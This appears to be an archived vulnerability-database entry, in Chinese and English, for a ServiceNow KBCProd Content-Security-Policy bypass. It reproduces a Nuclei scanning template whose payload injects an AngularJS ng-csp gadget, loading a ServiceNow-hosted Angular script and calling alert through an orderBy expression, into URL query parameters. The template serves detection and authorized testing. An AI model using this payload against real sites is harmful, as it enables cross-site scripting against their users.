---
title: 'servicenow-kbcprod-csp-bypass: Content-Security-Policy Bypass - ServiceNow KBCProd'
cve: ''
severity: 中危
type: ''
vendor: ''
product: ServiceNow KBCProd
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/servicenow-kbcprod-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/8MncRtTGUZqj9z5p0yEVwO5lWb7J-k7QIIULlXTX4JgN4wxkLwBWLzk_bLo6BZqBMqVVqQv25Hc-QsVQksXzeDcllgGmTRHEfmI-peTsOUPOYDmbjIxAIinVXlutTuKLPoI
references:
- https://s4e.io/tools/servicenow-kbcprod-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.servicenow.com/docs/r/platform-administration/ai-search/content-security-ais.html
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://support.servicenow.com/kb?id=kb_article_view&sysparm_article=KB1948695
---

# servicenow-kbcprod-csp-bypass: Content-Security-Policy Bypass - ServiceNow KBCProd

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8MncRtTGUZqj9z5p0yEVwO5lWb7J-k7QIIULlXTX4JgN4wxkLwBWLzk_bLo6BZqBMqVVqQv25Hc-QsVQksXzeDcllgGmTRHEfmI-peTsOUPOYDmbjIxAIinVXlutTuKLPoI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ServiceNow KBCProd
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: servicenow-kbcprod-csp-bypass

info:
  name: Content-Security-Policy Bypass - ServiceNow KBCProd
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,servicenow-kbcprod,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "servicenow.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: servicenow_kbcprod_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://kbcprod.service-now.com/scripts/angular_includes_1.5.11.jsx"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "servicenow_kbcprod_csp_xss == true"
# digest: 490a0046304402202e02dd34bcdcd77dc9803b07018a0d05a245de2e74b78ef9d38cc7b9fb34012102206aadf9feb94334a85555800d61b175e046d0ef475f9deac6c7c274b12cc9d41d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_servicenow-kbcprod-csp-bypass-content-security-policy-bypass-servicenow-kbcprod.yaml`](../../pocs/2025/2025_servicenow-kbcprod-csp-bypass-content-security-policy-bypass-servicenow-kbcprod.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/servicenow-kbcprod-csp-bypass.yaml
- https://s4e.io/tools/servicenow-kbcprod-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.servicenow.com/docs/r/platform-administration/ai-search/content-security-ais.html
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://support.servicenow.com/kb?id=kb_article_view&sysparm_article=KB1948695
